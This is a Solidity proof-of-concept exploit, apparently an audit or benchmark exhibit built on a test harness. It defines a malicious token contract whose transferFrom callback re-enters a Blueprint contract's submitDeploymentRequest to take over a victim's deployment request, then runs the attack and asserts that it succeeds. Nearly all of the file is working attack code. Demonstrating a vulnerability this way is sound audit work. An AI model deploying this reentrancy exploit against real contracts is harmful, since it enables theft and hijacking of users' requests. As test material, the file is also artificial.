// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprint_542_L09_r1 {
    function createAgentWithToken(
        bytes32 projectId,
        string calldata base64Proposal,
        address privateWorkerAddress,
        string calldata serverURL,
        address tokenAddress
    ) external returns (bytes32);

    function submitDeploymentRequest(bytes32 projectId, bytes32 requestID) external returns (bool);
}

contract MaliciousToken_542_L09_r1 {
    IBlueprint_542_L09_r1 public blueprint;
    bytes32 public victimProjectId;
    bytes32 public victimRequestId;
    bytes32 public attackerProjectId;
    bool public triggered;

    constructor(address _blueprint, bytes32 _victimProjectId, bytes32 _victimRequestId, bytes32 _attackerProjectId) {
        blueprint = IBlueprint_542_L09_r1(_blueprint);
        victimProjectId = _victimProjectId;
        victimRequestId = _victimRequestId;
        attackerProjectId = _attackerProjectId;
    }

    function attack() external {
        blueprint.createAgentWithToken(
            attackerProjectId,
            "attackerProposal",
            address(0),
            "attackerServer",
            address(this)
        );
    }

    function transferFrom(address, address, uint256) external returns (bool) {
        if (!triggered) {
            triggered = true;
            blueprint.submitDeploymentRequest(victimProjectId, victimRequestId);
        }
        return true;
    }
}

contract Exploit_542_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        bytes32 vp1 = keccak256("victimProject1");
        bytes32 vp2 = keccak256("victimProject2");

        vm.prank(victim);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(vp1, "proposal1", "server1");
        vm.prank(victim);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(vp2, "proposal2", "server2");

        bytes4 sel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

        vm.prank(workerAddress);
        bool okBefore = _probe("workerPickup", address(blueprint), abi.encodeWithSelector(sel, vp1, req1));
        assertTrue(okBefore, "before probe failed");

        bytes32 attackerProject = keccak256("attackerProject");
        MaliciousToken_542_L09_r1 token = new MaliciousToken_542_L09_r1(address(blueprint), vp2, req2, attackerProject);
        _attacker(address(token));

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);

        token.attack();

        vm.prank(workerAddress);
        bool okAfter = _probe("workerPickup", address(blueprint), abi.encodeWithSelector(sel, vp2, req2));
        assertFalse(okAfter, "after probe succeeded");
    }
}
